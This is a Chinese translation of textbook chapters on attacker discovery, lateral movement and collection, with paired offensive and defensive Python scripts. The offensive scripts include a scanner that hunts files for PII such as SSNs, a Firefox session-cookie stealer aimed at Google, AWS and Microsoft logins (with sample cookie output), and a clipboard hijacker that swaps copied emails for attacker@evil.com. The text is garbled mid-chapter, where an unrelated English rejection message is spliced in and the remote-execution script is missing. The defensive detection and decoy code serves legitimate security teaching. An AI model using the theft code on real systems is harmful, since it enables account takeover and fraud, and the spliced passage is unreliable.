如图所示，此事件包括用户名、域和账户的权限。管理员和 SYSTEM 账户都会触发这些事件。

### DetectAdminLogin.py

```
import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):
    logs = []
    if not filename:
        h = win32evtlog.OpenEventLog(server,logtype)
    else:
        h = win32evtlog.OpenBackupEventLog(server,filename)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectAdministratorLogin():
    events = QueryEventLog(4672)
    for event in events:
        if event.StringInserts[0].startswith("S-1-5-21"):
            print("Login attempt by %s at %s" %
                  (event.StringInserts[1],event.TimeGenerated))

DetectAdministratorLogin()
```

所示的代码示例 `DetectAdminLogin` 使用 Python 的 `win32evtlog` 模块提取特殊账户登录的记录。`DetectAdministratorLogin` 函数遍历这些事件，并识别出 SID 以 `S-1-5-21` 开头的事件，这表示一个用户账户。

## 运行代码

修改 `LastLogin.py` 中的 `decoyAccounts` 变量，以包含系统中存在的账户名称。运行代码应产生类似以下的输出：

```
>python LastLogin.py
testuser last logged in 7/31/2021 3:06:42 PM
```

此输出显示了 `testuser` 账户的上次登录时间，但没有显示 `tester` 账户的。这是因为 `tester` 是一个已创建但从未被访问过的账户，与 `testuser` 不同。它缺少 `Last Logon` 时间表明它未被未经授权的用户访问过。

现在，在管理员命令提示符下运行 `DetectAdminLogin.py`。如果您最近使用管理员账户登录，您应该会看到类似以下的输出：

```
>python DetectAdminLogin.py
Login attempt by <username> at 2021-08-31 22:13:41
Login attempt by <username> at 2021-08-31 22:13:41
```

这些结果表明，具有特殊权限的用户最近登录了计算机。根据最小权限原则，提升的权限应仅在必要时授予或使用，因此此访问尝试可能需要进一步调查。

需要注意的是，Windows 仅将此日志信息保存很短的时间（通常少于一天）。应定期收集和处理日志和警报，以确保不会错过重要事件。

## 文件和目录发现

现代企业依赖计算机运行，这意味着平均系统可以存储大量敏感且有价值的数据。数据的数量和价值可能因系统而异，但每台计算机都有对攻击者感兴趣的内容。

在系统上识别出敏感信息的攻击者可能会窃取它进行转售，或使用勒索软件对其进行加密。或者，在系统上发现的数据可能对横向移动或制作鱼叉式网络钓鱼活动有价值。然而，在攻击者可以使用这些数据之前，他们需要找到它。

## 识别有价值的文件和文件夹

许多人难以在自己的计算机上定位自己的文件，因此攻击者在识别他人系统上感兴趣的文件时可能更加困难。然而，Python 有一些内置功能，可以提高文件发现的便捷性和效率。

### FileDiscovery.py

import os,re
from zipfile import ZipFile

email_regex = '[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,3}'
phone_regex = '[(]?[0-9]{3}[)]?-[0-9]{3}-[0-9]{4}'
ssn_regex = '[0-9]{3}-[0-9]{2}-[0-9]{4}'
regexes = [email_regex, phone_regex, ssn_regex]
def findPII(data):
    matches = []
    for regex in regexes:
        m = re.findall(regex,data)
        matches += m
    return matches

def printMatches(filedir,matches):
    if len(matches)> 0:
        print(filedir)
        for match in matches:
            print(match)

def parseDocx(root,docs):
    for doc in docs:
        matches = None
        filedir = os.path.join(root,doc)
        with ZipFile(filedir,"r") as zip:
            data = zip.read("word/document.xml")
            matches = findPII(data.decode("utf-8"))
        printMatches(filedir,matches)

def parseText(root,txts):
    for txt in txts:
        filedir = os.path.join(root,txt)
        with open(filedir,"r") as f:
            data = f.read()
        matches = findPII(data)
        printMatches(filedir,matches)

txt_ext = [".txt",".py",".csv"]

def findFiles(directory):
    for root,dirs,files in os.walk(directory):
        parseDocx(root,[f for f in files if
f.endswith(".docx") ])
        for ext in txt_ext:
            parseText(root,[f for f in files if
f.endswith(ext)])

directory = os.path.join(os.getcwd(),"Documents")
findFiles(directory)

代码示例 `FileDiscovery.py` 会搜索目录树，查找可能包含有价值数据的文件。如果发现此类数据，它会将数据及其所在文件的名称提供给攻击者。

## 用于数据发现的正则表达式

敏感且有价值的数据可能以多种不同的形式存在。其中一些类型的数据比其他类型更容易在文件中检测到。
正则表达式对于在文件中检测个人身份信息（PII）和其他有价值的数据非常有用，但它们在结构良好、易于定义数据格式的数据上效果最佳。示例如下：

- **电话号码：** 在一个国家或地区内，电话号码遵循固定的格式，这使得为它们定义正则表达式变得容易。例如，美国电话号码通常写作 (123) 456-7890，可以带括号和破折号，也可以不带。
- **政府标识符：** 政府身份证号码也遵循固定格式。例如，美国社会安全号码（SSN）写作 123-45-6789。
- **电子邮件地址：** 编写一个匹配所有有效电子邮件地址的正则表达式很困难，但大多数电子邮件地址并不超出常规范围。这使得编写一个在大多数情况下都有效的正则表达式成为可能。

`FileDiscovery` 中的 `regexes` 变量包含了用于美国电话号码、SSN 和电子邮件地址的正则表达式。`findPII` 函数将接收从文件中提取的一块数据，并遍历这些正则表达式，查看是否有任何匹配项。

## 解析不同的文件格式

数据可以以多种形式存储在计算机上。虽然 `.txt` 和 `.docx` 文件具有许多相同的功能，但它们的文件格式非常不同。`findFiles` 函数使用 `os.walk` 搜索目录，并将发现的任何文本或 Microsoft Word 文件发送出去，使用正则表达式进行读取和 PII 测试。

对于文本文件，提取其内容很容易。Python 具有内置的文件读取功能，允许将文件内容读入变量并发送进行分析。

另一方面，Microsoft Office 文件更难解析。在底层，`.docx` 或 `.xlsx` 文件实际上是一个包含几个不同文件的压缩存档。

对于 `.docx` 文件，代码会提取压缩存档并访问 `word` 文件夹中名为 `document.xml` 的文件。该文件包含文件的文本内容，使用 Python 的 `zipfile` 模块可以提取并分析其中的 PII。

## 运行代码

`FileDiscovery.py` 文件旁边应该有一个名为 `Documents` 的文件夹。其中包含几个 `FileDiscovery` 将搜索有价值数据的假文件。运行代码应产生类似以下的结果：

```
>python FileDiscovery.py
C:\Users\hepos\Documents\Resume.docx
fake@gmail.com
(123)-456-7890
C:\Users\hepos\Documents\clients.csv
fake2@yahoo.com
(987)-654-3210
123-45-6789
```

如图所示，代码成功识别了诱饵文件中包含的电子邮件地址、电话号码和 SSN。这些信息可能被用于未来的欺诈或在暗网上出售。

## 创建蜜罐文件和文件夹

访问包含有价值和敏感数据的文件本身并不是可疑或恶意的活动。事实上，这是许多员工日常业务的一部分。监控系统中任何包含敏感数据的文件的访问尝试会产生大量的误报。更好的方法是监控那些可能与合法文件同时被访问的诱饵内容。

## 监控诱饵内容

可以通过几种不同的方式监控文件访问。一种选择是跟踪与文件关联的时间戳。

### MonitorDecoyContent.py

```python
import pathlib

def getTimestamps(filename):
    fname = pathlib.Path(filename)
    stats = fname.stat()
    if not fname.exists(): # File deleted
        return []
    return(stats.st_ctime,stats.st_mtime,stats.st_atime)

def checkTimestamps(filename,create,modify,access):
    stats = getTimestamps(filename)
    if len(stats) == 0:
        return False # File deleted
    (ctime,mtime,atime) = stats
    if float(create) != float(ctime):
        return False    # File creation time is incorrect
    elif float(modify) != float(mtime):
        return False    # File modify time is incorrect
    elif float(access) != float(atime):
        return False    # File access time is incorrect
    return True

def checkDecoyFiles():
    with open("decoys.txt","r") as f:
        for line in f:
            vals = line.rstrip().split(",")
            if not checkTimestamps(vals[0],vals[1],vals[2],vals[3]):
                print("%s has modified attributes." % vals[0])

checkDecoyFiles()
```

所示的代码示例 `MonitorDecoyContent` 旨在监控 `decoys.txt` 中列出的一组文件。当这些诱饵文件被创建时，它们的创建、修改和访问时间也被记录在 `decoys.txt` 中。

当运行 `MonitorDecoyContent` 时，它使用 `pathlib` 模块访问与每个文件关联的统计信息。这些统计信息包括文件的创建、修改和访问时间。在 `checkTimestamps` 函数中，这些值与记录的值进行比较。如果存储的值与文件的计算值不匹配，则程序报告该文件已被篡改。

## 创建诱饵内容

在我们能够使用存储的时间戳来监控诱饵文件是否被篡改之前，我们需要生成存储的时间戳。这里的代码示例 `CreateDecoyContent.py` 就是这样做的：

### CreateDecoyContent.py

```python
import pathlib

def getTimestamps(filename):
    fname = pathlib.Path(filename)
    stats = fname.stat()
    if not fname.exists(): # File deleted
        return []
    return(stats.st_ctime,stats.st_mtime,stats.st_atime)

def createDecoyFiles(filenames):
    with open("decoys.txt","w") as f:
        for file in filenames:
            (ctime, mtime, atime) = getTimestamps(file)
            f.write("%s,%s,%s,%s\n" %
            (file,ctime,mtime,atime))

decoys =
[r"Documents\clients.csv",r"Documents\Resume.docx"]
createDecoyFiles(decoys)
```

该代码示例使用与前一个示例相同的 `getTimestamps` 函数来收集各种文件的时间戳数据。这些数据是为 `FileDiscovery.py` 检查的相同文件收集的，并存储在 `decoys.txt` 文件中。

## 运行代码

要创建一组基线时间戳，请运行 `CreateDecoyContent`。执行此操作后，运行 `MonitorDecoyContent` 应该不会产生任何输出：

```
>python MonitorDecoyContent.py
```

由于自基线创建以来文件未被访问，因此未检测到篡改。现在，运行 `FileDiscovery`，它将访问作为诱饵内容被跟踪的两个文件。之后运行 `MonitorDecoyContent` 应产生以下输出：

```
>python MonitorDecoyContent.py
Documents\clients.csv has modified attributes.
Documents\Resume.docx has modified attributes.
```

如图所示，两个文件的属性都已修改。这是因为它们的访问时间戳不再正确。

`MonitorDecoyContent` 为尝试访问诱饵文件提供了一些检测能力，但它不是一个完美的解决方案。通过时间戳篡改，可以将时间戳重置为其原始值。但是，此文件提供了对简单访问敏感数据尝试的检测。

## 总结

在本章中，我们探讨了攻击者在目标环境中执行发现的一些方式。代码示例演示了如何使用 Python 代码来自动化和简化发现过程。

本章的前半部分侧重于用户账户发现。攻击性代码收集了关于用户账户的易于访问的数据，而防御性代码则监控对诱饵和特权账户的登录尝试。

第二个攻击性代码示例展示了如何使用 Python 通过正则表达式和文件系统搜索数据。

## 建议练习

- 1. Windows 事件日志中，特殊登录事件包含与目标账户关联的权限。请修改 `DetectAdminLogin.py` 以同时收集此信息。
- 2. Windows 操作系统上的许多文件采用 UTF-16LE 编码，而非 UTF-8 编码。请更新 `FileDiscovery.py` 以支持这两种编码。
- 3. `FileDiscovery.py` 包含用于几种敏感数据类型的正则表达式。请为其他结构良好的数据类型（如支付卡数据）开发正则表达式，并将其集成到代码中。
- 4. 目前，`FileDiscovery.py` 仅处理几种类型的文件。请扩展解析器以包含其他常见文件类型。

# 第 9 章
## 横向移动

迄今为止，MITRE ATT&CK 的各个阶段主要关注于在目标系统上获得初始立足点并收集其可用信息。在本章中，我们将开始探讨如何扩展这一立足点，并在目标网络中横向移动，以实现我们的整体目标。

横向移动是 MITRE ATT&CK 框架中最小的战术之一。如 [图 9.1](#figure-9-1) 所示，它包含九个技术，共计 18 个子技术。

![](img/9ee6ebb7ef7c03336437471946d072b1_169_0.png)

在本章中，我们将重点关注远程服务和使用备用身份验证材料这两个技术。更具体地说，我们将探讨如何利用 Python 来利用 Windows 上的网络文件共享，以及从浏览器中窃取网络会话 Cookie。

本章的代码示例档案可在 [https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- RemoteServices.py
- DetectSMB.py
- WebSessionCookieHijack.py
- CreateFakeCookie.py
- DetectDecoyCookies.py

## 远程服务

存在几种不同的远程服务，为用户和管理员提供对其系统的远程访问。其中一些服务旨在远程控制计算机，例如 RDP 和 SSH。其他服务则旨在提供对特定功能或文件的访问。

Windows 网络共享旨在提供对系统上文件的远程访问。虽然 Windows 机器上的任何文件夹都可以设置为通过网络共享，但某些共享是默认存在的。这些管理共享为授权访问的用户提供了广泛的访问权限。

## 利用 Windows 管The request was rejected because it was considered high risk

from scapy.all import *
import re,struct

def processPacket(p):
    if not p.haslayer(SMB2_Header):
        return
    cmd = p[SMB2_Header].Command
    if cmd in [1280]:
        d = p[Raw].load.decode("utf-16")
        matches = re.findall("[ -~]*[.][ -~]*",d)
        if matches:
            print("检测到文件操作: %s" % matches)
    elif cmd == 256:
        load = p[Raw].load
        try:
            ind = load.index(bytes("NTLMSSP","utf-8"))
        except:
            return
        if ind> -1 and load[ind+8] == 3:
            nameLen = struct.unpack("<h",load[ind+36:ind+38])[0]
            offset = ind+struct.unpack("<hh",load[ind+40:ind+44])[0]
            username = load[offset:offset+nameLen].decode("utf-16")
            print("账户访问尝试: %s" % username)

sniff(offline="SMB.pcapng",prn=processPacket)

代码示例 `DetectSMB.py` 使用 `scapy` 监控网络中的 SMB 流量。随后可以解析这些流量，获取有关 SMB 使用方式的有用信息。

## 监控文件操作

`RemoteServices` 执行的第一个操作是将文件上传到管理共享。[图 9.2](Figure 9.2) 展示了 Wireshark 中一个包含文件操作的示例数据包。

![](img/9ee6ebb7ef7c03336437471946d072b1_176_0.png)

### 图 9.2：Wireshark 中的 SMB 文件创建

在图中，`Command` 的值为 `0x5`，这是文件创建的代码。然而，它以 16 位小端序值（`05 00`）存储。`scapy` 将其误读为大端序值，因此当查看 `SMB2 Header` 中的 `Command` 值时，值 `1280` 表示一个 `Create` 命令。

在图中，我们还看到会话期间正在创建的文件名：`malicious.py`。虽然 Wireshark 将其清晰地分解显示，但 `scapy` 并不会这样做。不过，我们仍然可以通过数据包载荷（`p[Raw].load`）访问请求的主体。

该载荷的内容以 UTF-16 编码，因此解码后会产生我们可以搜索的 ASCII 字符串。使用正则表达式，我们可以搜索看起来像文件名的内容，如果找到则打印出来。

使用的正则表达式是 `[ -~]*[.][ -~]*`。它搜索一系列可打印字符、一个句点和另一系列可打印字符。在 ASCII 中，空格是第一个可打印字符，波浪号（~）是最后一个，因此范围 [ -~] 匹配任何可打印字符。

## 检测认证尝试

`RemoteServices.py` 程序还使用 `pypsexec` 在远程系统上执行命令。虽然用于此操作的流量是加密的，但我们可以寻找通过 SMB 进行的登录尝试。

[图 9.3](#figure-9-3) 展示了一个 SMB 会话设置数据包。同样，虽然它以小端序 1 存储，但 `scapy` 将其解释为 256。

![](img/9ee6ebb7ef7c03336437471946d072b1_177_0.png)

### 图 9.3：Wireshark 中的 SMB 认证

在此图中，我们看到用户名为 `Howard`。该值的长度为 12，距离 NTLM 安全服务提供程序（NTLMSSP）结构的起始位置偏移量为 120。由于 `scapy` 没有为我们分解这些数据包字段，我们需要自己在数据包中查找用户名。

NTLMSSP 结构以文本 `NTLMSSP` 开头，使其在数据包载荷中易于找到。调用 `index` 函数可以获取该字符串在数据包载荷起始位置的偏移量。

如果此索引为非负数（意味着字符串存在）且其后的字节值为 3（表示这是一个 NTLM 认证消息），则我们开始搜索用户名。

在 NTLMSSP 结构中，用户名长度字段位于 `NTLMSSP` 标签之后 36 字节处，用户名偏移量位于其后 40 字节处。调用 `struct` 将这些值从小端序转换为大端序，得到 Wireshark 捕获中显示的值 12 和 120。

根据此偏移量和长度，我们可以从数据包载荷中提取用户名。与其他值一样，这也是 UTF-16 编码的，因此在打印前需要解码。

## 运行代码

`DetectSMB` 当前配置为处理 `SMB.pcapng` 中的流量捕获。在与此数据包捕获相同的文件夹中运行代码，将产生类似以下的结果：

```
>python DetectSMB.py
账户访问尝试: Howard
检测到文件操作: ['malicious.py']
检测到文件操作: ['malicious.py']
检测到文件操作: ['Desktop.ini']
检测到文件操作: ['malicious.py8']
检测到文件操作: ['AutoRun.inf']
检测到文件操作: ['malicious.py']
检测到文件操作: ['malicious.py']
账户访问尝试: Howard
```

这些结果显示了文件操作和后续命令的认证。此外，显示了多个文件操作，表明 `malicious.py` 和其他文件在远程系统上被创建。

## 使用替代认证材料

向系统进行认证的标准方式是通过用户名和密码、智能卡和 PIN 等。然而，这些认证方式可能很繁琐，因此在初始认证后，许多系统使用替代认证材料来存储已认证用户的会话状态。

这些替代认证介质的示例包括哈希、Kerberos 票据、访问令牌和 Web 会话 Cookie。在本节中，我们将探讨如何使用 Python 从浏览器的缓存中提取会话 Cookie。

## 收集 Web 会话 Cookie

Web 会话 Cookie 旨在使网站更易于使用。浏览器可以存储认证信息，并将其与后续请求一起发送，而不是要求用户重新认证网站上的每个页面或每个会话。

**WebSessionCookieHijack.py**

```python
import sqlite3,os

profile = ""
username = ""
firefoxPath = os.path.join(
    "C:\Users",
    username,
    "AppData\Roaming\Mozilla\Firefox\Profiles",
    profile,
    "cookies.sqlite")

conn = sqlite3.connect(firefoxPath)
c = conn.cursor()
c.execute("SELECT * FROM moz_cookies")

data = c.fetchall()


# 来源:
https://embracethered.com/blog/posts/passthecookie/
cookies = {
    ".amazon.com": ["aws-userInfo", "aws-creds"],
    ".google.com": ["OSID", "HSID", "SID", "SSID",
"APISID", "SAPISID",
        "LSID"],
    ".microsoftonline.com": ["ESTSAUTHPERSISTENT"],
    ".facebook.com": ["c_user","cs"],
    ".onelogin.com": ["sub_session_onelogin.com"],
    ".github.com": ["user_session"],
    ".live.com": ["RPSSecAuth"],
    ".fake.com": ["name"]
}
for cookie in data:
    for domain in cookies:
        if cookie[4].endswith(domain) and cookie[2] in
cookies[domain]:
            print("%s %s %s" % (cookie[4],
cookie[2],cookie[3][:20])))
```

在系统上存储认证信息的问题在于，攻击者可能能够访问它。代码示例 `WebSessionCookieHijack.py` 从 Firefox 的缓存中收集某些会话 Cookie。这些 Cookie 随后可用于未经授权地访问用户账户。

## 访问 Web 会话 Cookie

Firefox 支持在单个 Windows 用户账户内使用多个不同的用户配置文件。每个配置文件的 Cookie 是单独存储的，因此需要知道目标配置文件的名称。可以通过在 Firefox 搜索栏中输入 `about:profiles` 或在 Windows 上的用户目录中访问 `AppData\Roaming\Mozilla\Firefox\Profiles\` 来找到配置文件名称。

与之前讨论的 Google Chrome 密码类似，Firefox 将 Cookie 信息存储在 SQLite 数据库中。在 Windows 上，此数据库位于 `C:\Users\<Username>\AppData\Roaming\Mozilla\Firefox\Profiles\<profile>\cookies.sqlite`。

与 Chrome 密码不同，Firefox 中的 Cookie 未加密存储。使用 Python 的 `sqlite3` 库，可以连接到 Cookie 数据库，并使用查询 `SELECT * FROM moz_cookies` 提取所有 Cookie。

`moz_cookies` 表包含多个列，但最重要的包括以下内容：

- **name**：Cookie 的名称（`cookie[2]`）
- **value**：Cookie 的值（`cookie[3]`）
- **host**：Cookie 使用的域名（`cookie[4]`）

由于系统上可能存储大量 Cookie，代码重点关注高价值 Cookie，例如与社交媒体和云服务相关的 Cookie。这些 Cookie 的域名和名称包含在 cookies 字典中。

从 SQLite 数据库提取数据后，代码遍历 Cookie 并检查每个是否为目标 Cookie。如果是，则打印 Cookie 的域名、名称和值。

## 运行代码

出于显示目的，当前代码编写为仅打印每个 Cookie 的前 20 个字符。如果需要，可以更改此设置，然后运行代码以产生类似以下的结果：

## 创建欺骗性 Web 会话 Cookie

Cookie 是许多网站正常运作的合法组成部分，因此在某些情况下，限制或消除其使用并非可行选项。一种替代方案是监控这些 Cookie 是否被攻击者访问和滥用。

## 创建诱饵 Cookie

如果频繁使用 Firefox，监控对 Firefox Cookie 数据库文件的访问是不可持续的。然而，通过创建诱饵 Cookie 并监控其使用情况，可以检测攻击者是否正在访问和滥用它们。

## CreateFakeCookie.py

```python
import os,sqlite3,time
from datetime import datetime,timedelta

user = ""
profile = ""
firefoxPath = os.path.join(
    "C:\Users",
    user,
    "AppData\Roaming\Mozilla\Firefox\Profiles",
    profile,
    "cookies.sqlite")

def createFakeCookie(name,value,host,path):
    exp = datetime.now()+timedelta(weeks=4)
    expiry = time.mktime(exp.timetuple())
    dt = datetime.now()
    lastAccessed = \
        time.mktime(dt.timetuple())*1e6+dt.microsecond
    creationTime = \
        time.mktime(dt.timetuple())*1e6+dt.microsecond
    query = "INSERT INTO moz_cookies \
        ('name','value','host','path',\
        'expiry','lastAccessed','creationTime','isSecure','isHttpOnly',\
        'schemeMap') VALUES \
        ('%s','%s','%s','%s','%d','%d','%d','%d',\
        '%d','%d');" % \
        (name,value,host,path,expiry,lastAccessed,\
        creationTime,0,0,2)

    conn = sqlite3.connect(firefoxPath)
    c = conn.cursor()
    c.execute(query)
    conn.commit()
    c.close()
    return

createFakeCookie("name","ASDF",".fake.com","/")
```

代码示例 `CreateFakeCookie.py` 将欺骗性 Cookie 插入 Firefox 的数据库。执行此操作的第一步是识别 `moz_cookies` 表中的列。这可以通过以下代码完成：

```python
conn = sqlite3.connect(firefoxPath)
c = conn.cursor()
res = c.execute("SELECT name FROM PRAGMA TABLE_INFO('moz_cookies');")
res.fetchall() [
    ('id',),
    ('originAttributes',),
    ('name',),
    ('value',),
    ('host',),
    ('path',),
    ('expiry',),
    ('lastAccessed',),
    ('creationTime',),
    ('isSecure',),
    ('isHttpOnly',),
    ('inBrowserElement',),
    ('sameSite',),
    ('rawSameSite',),
    ('schemeMap',)]
```

在这些值中，`name`、`value` 和 `host` 是需要设置的最重要的字段。其他一些字段有可接受的默认值，而另一些则默认为 `Null`。

`createFakeCookie` 函数创建假 Cookie 并将其插入 Mozilla 的 Cookie 数据库。`name`、`value` 和 `host` 作为参数提供，代码使用 `datetime` 和 `time` 模块计算所需的时间戳。其余值设置为 `moz_cookies` 表中的常用值。

定义将 Cookie 插入表的查询后，使用 Python 的 `sqlite3` 模块执行该查询。如果成功，应该会存在一个属于域名 `.fake.com`、名为 `name`、值为 `ASDF` 的 Cookie。

## 监控诱饵 Cookie 的使用

欺骗性 Cookie 本身只会浪费攻击者的时间，因为他们会尝试使用假 Cookie 登录在线服务。然而，这些 Cookie 也可用于检测攻击者是否已访问 Firefox 的 Cookie 缓存。

## DetectDecoyCookies.py

```python
from scapy.all import *
from scapy.layers.http import *

decoy_domains = [".fake.com"]

def processHTTP(p):
    if p.haslayer(HTTPRequest):
        if p[HTTPRequest].Cookie:
            host = p[HTTPRequest].Host.decode()
            decoy = [host.endswith(d) for d in decoy_domains]
            if True in decoy:
                print("Request to decoy domain %s from %s"
                      % (host,p[IP].src))

sniff(offline="decoyCookie.pcap",prn=processHTTP)
```

代码示例 `DetectDecoyCookies.py` 使用 `scapy` 监控网络流量中的已知诱饵 Cookie。如果 HTTP 请求包含 Cookie，则会检查关联的主机名是否在诱饵域名列表中。

如果请求的域名包含诱饵 Cookie，则会打印主机名和客户端 IP 地址。如果检测到任何内容，则意味着与诱饵 Cookie 存储在同一 Firefox Cookie 缓存中的任何其他 Cookie 也可能已泄露。

## 运行代码

在使用 `CreateFakeCookie.py` 创建假 Cookie 之前，请编辑代码以设置 `username` 和 `profile` 变量。设置好 `username` 和 `profile` 后，运行 `CreateFakeCookie.py`。如果没有产生输出，则说明代码已正确执行。

要查看修改后 Cookie 的结果，请再次运行 `WebSessionCookieHijack.py`。这应该会产生类似于以下内容的输出：

```
>python WebSessionCookieHijack.py
chat.google.com OSID BQgWWRGwUyEkwJNicPt-
.google.com SID BAgWWb29tpC0_DjNLPFd
.google.com HSID AoH7krPaaCt1LVLIZ
.google.com SSID AKM3y4PcbtdnPdFMi
.google.com APISID WtE8yWFcVuokp6Vh/A6V
.google.com SAPISID q4UraZEf7oSoZnXj/AoR
mail.google.com OSID BAgWWd3i_M8YbRT_QMrm
admin.google.com OSID BAgWWfjxf6Vdgg7QF3YO
accounts.google.com LSID ah|doritos|o.admin.g
mail-settings.google.com OSID BAgWWWlZV28xKaIcutMD
myaccount.google.com OSID BAgWWR84VZHw67ibFhWX
.amazon.com aws-userInfo %7B%22arn%22%3A%22ar
calendar.google.com OSID BQgWWcHNLjZW3o3l4vID
.login.microsoftonline.com ESTSAUTHPERSISTENT 0.AW8ATyT-JA6J70a-L6
.fake.com name ASDF
```

我们看到存在一个属于域名 `.fake.com` 的 Cookie。这是由我们的代码生成的假 Mozilla Cookie。此 Cookie 最终会过期，但也可以通过将相应的用户名和配置文件添加到 `CookieCleanup.py` 并运行它来移除。

现在，尝试在与 `decoyCookie.pcap` 文件相同的目录中运行 `DetectDecoyCookies`。它应该会产生以下结果：

```
>python DetectDecoyCookies.py
Request to decoy domain www.fake.com from 192.168.50.209
```

如图所示，检测到一个包含诱饵 Cookie 的 HTTP 请求。但是，由于此数据仅对未加密的请求可见，因此该代码仅适用于 HTTP 流量，或在使用 SSL 检查在 Web 代理上拦截和检查未加密流量时有效。

## 总结

横向移动通常是实现攻击者活动目标的重要组成部分。在本章中，我们探讨了如何利用网络文件共享和 Web 会话 Cookie 进行横向移动。第一个代码示例展示了如何使用 Python 和 SMB 协议将恶意文件上传到远程共享并在远程系统上执行命令。相应的防御代码监控网络流量以检测这些活动的迹象。

本章的其余部分讨论了浏览器 Cookie 缓存。使用 Python 代码从 Firefox 的 Cookie 缓存中提取 Cookie，并将欺骗性 Cookie 插入缓存，同时监控网络流量以检测其使用情况。

## 建议练习

- 1. `RemoteServices.py` 将恶意代码上传到网络共享。修改代码以在目标系统上运行此文件。
- 2. 编写代码以检测正在运行保存在共享驱动器中的可执行文件的进程。
- 3. 目前，`DetectSMB` 仅监控文件创建流量。修改代码以跟踪其他文件操作。
- 4. `WebSessionCookieHijack.py` 从 Firefox 提取 Web 会话 Cookie。扩展代码以从其他浏览器（如 Google Chrome）提取 Cookie。

# 第10章
收集情报

数据收集是许多网络攻击活动的核心组成部分。它是数据泄露的主要目标，对勒索软件攻击的定向至关重要，并且有助于实施鱼叉式网络钓鱼和账户接管攻击。

MITRE ATT&CK框架在其“收集”战术中涵盖了收集有用情报的各种方法。图10.1展示了该战术的17种技术。

![图10.1：MITRE ATT&CK：收集](img/9ee6ebb7ef7c03336437471946d072b1_188_0.png)

**图10.1：** MITRE ATT&CK：收集

这些技术涵盖了情报收集的两个方面：收集数据的方法，以及自动化收集或为数据渗出做准备的流程。本章重点介绍第一类中的两种技术：剪贴板数据和电子邮件收集。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforc cybersecurity 找到，包含以下示例代码文件：

- ModifyClipboard.py
- MonitorClipboard.py
- LocalEmailFiles.py
- FindEmailArchives.py

## 剪贴板数据

对许多人来说，系统剪贴板对他们的计算机使用至关重要。能够从一个位置复制数据并粘贴到另一个位置，可以提高效率，并有助于减少因打字错误导致的错误。

因此，系统剪贴板通常包含敏感信息。通过监控剪贴板，攻击者无需搜索整个文件系统即可识别计算机上的有价值数据。此外，通过修改剪贴板的内容，可能窃取更多数据甚至金钱，方法是将复制到剪贴板的电子邮件或加密货币地址替换为攻击者的地址。

## 从剪贴板收集数据

从任何应用程序都可以访问系统剪贴板。它被设计为系统资源，这使其既极其有用，又具有潜在危险。

### ModifyClipboard.py

```python
import win32clipboard,re
from time import sleep

attacker_email = "attacker@evil.com"
emailregex = '^[a-z0-9]+[\._]?[a-z0-9]+[@]\w+[.]\w{2,3}$'

while True:
    win32clipboard.OpenClipboard()
    data = win32clipboard.GetClipboardData().rstrip()
    if (re.search(emailregex,data)):
        win32clipboard.EmptyClipboard()
        win32clipboard.SetClipboardText(attacker_email)
    win32clipboard.CloseClipboard()
    sleep(1)
```

代码示例 `ModifyClipboard.py` 旨在利用剪贴板进行数据收集。它监控剪贴板中的特定类型数据，然后将复制的值替换为攻击者选择的值。

## 访问Windows剪贴板

Python的 `win32clipboard` 模块提供了读取和修改存储在Windows剪贴板中数据的能力。`ModifyClipboard` 使用此模块中的几个函数来实现其目标，包括以下函数：

- **OpenClipboard**：此函数打开剪贴板以进行读取或编辑，并阻止修改剪贴板的内容，直到调用 `CloseClipboard`。
- **GetClipboardData**：此函数读取剪贴板的内容。格式取决于剪贴板内容的格式（文本、文件、图像等）。
- **EmptyClipboard**：此函数清空剪贴板的内容，并将所有权分配给打开剪贴板的窗口。
- **SetClipboardText**：此函数将提供的文本放入剪贴板。
- **CloseClipboard**：此函数关闭剪贴板，允许其他窗口访问它。

通过使用 `GetClipboardData` 定期轮询剪贴板的内容，攻击者可以确定是否有感兴趣的数据存储在剪贴板上。如果是这种情况，`ModifyClipboard` 会将该数据替换为攻击者提供的版本。

## 替换剪贴板数据

实现此目标的第一步是确定剪贴板上的数据是否对攻击者*感兴趣*。在代码示例中，`ModifyClipboard` 查找与电子邮件地址的简单正则表达式匹配的数据。

如果剪贴板包含电子邮件地址，则该地址将被替换为攻击者的电子邮件地址。虽然这个电子邮件地址显然是假的（attacker@email.com），但攻击者可以使用相似的地址来避免检测。

例如，将任何具有 company.com 域名的电子邮件地址替换为 cornpany.com 域名的地址，发送者不太可能注意到。如果攻击者拥有 cornpany.com 域名，他们可以配置其邮箱以接受来自 @company.com 地址的所有邮件，确保他们收到任何意外发送给他们的消息。

## 运行代码

在终端中，运行 `ModifyClipboard.py`。然后，复制看起来像电子邮件地址的数据（如 manager@company.com）。

复制数据后，粘贴复制的数据。如果代码有效，粘贴的结果应该是 attacker@email.com。

## 防御者的剪贴板管理

保护系统剪贴板免受滥用很困难，因为剪贴板被设计为计算机上运行的所有应用程序都可读写。检测应用程序通过从剪贴板读取敏感信息来窃取信息是不可行的。

### MonitorClipboard.py

```python
import win32gui, win32api, ctypes
from win32clipboard import GetClipboardOwner
from win32process import GetWindowThreadProcessId
from psutil import Process

allowlist = []
def processEvent(hwnd,msg,wparam,lparam):
    if msg == 0x031D:
        try:
            win = GetClipboardOwner()
            pid = GetWindowThreadProcessId(win)[1]
            p = Process(pid)
            name = p.name()
            if name not in allowlist:
                print("Clipboard modified by %s" % name)
        except:
            print("Clipboard modified by unknown process")

def createWindow():
    wc = win32gui.WNDCLASS()
    wc.lpfnWndProc = processEvent
    wc.lpszClassName = 'clipboardListener'
    wc.hInstance = win32api.GetModuleHandle(None)
    class_atom = win32gui.RegisterClass(wc)
    return win32gui.CreateWindow(class_atom,
        'clipboardListener',
        0, 0, 0, 0, 0, 0, 0, wc.hInstance, None)

def setupListener():
    hwnd = createWindow()
    ctypes.windll.user32.AddClipboardFormatListener(hwnd)
    win32gui.PumpMessages()

setupListener()
```

然而，监控对剪贴板的恶意修改是可能的。代码示例 `MonitorClipboard.py` 监听剪贴板内容的变化，并检查是哪个应用程序执行了更改。通过开发一个简单地合法使用剪贴板的应用程序（如网络浏览器、文本编辑器等）的允许列表，可以检测可能具有恶意性的异常修改。

## 监控剪贴板

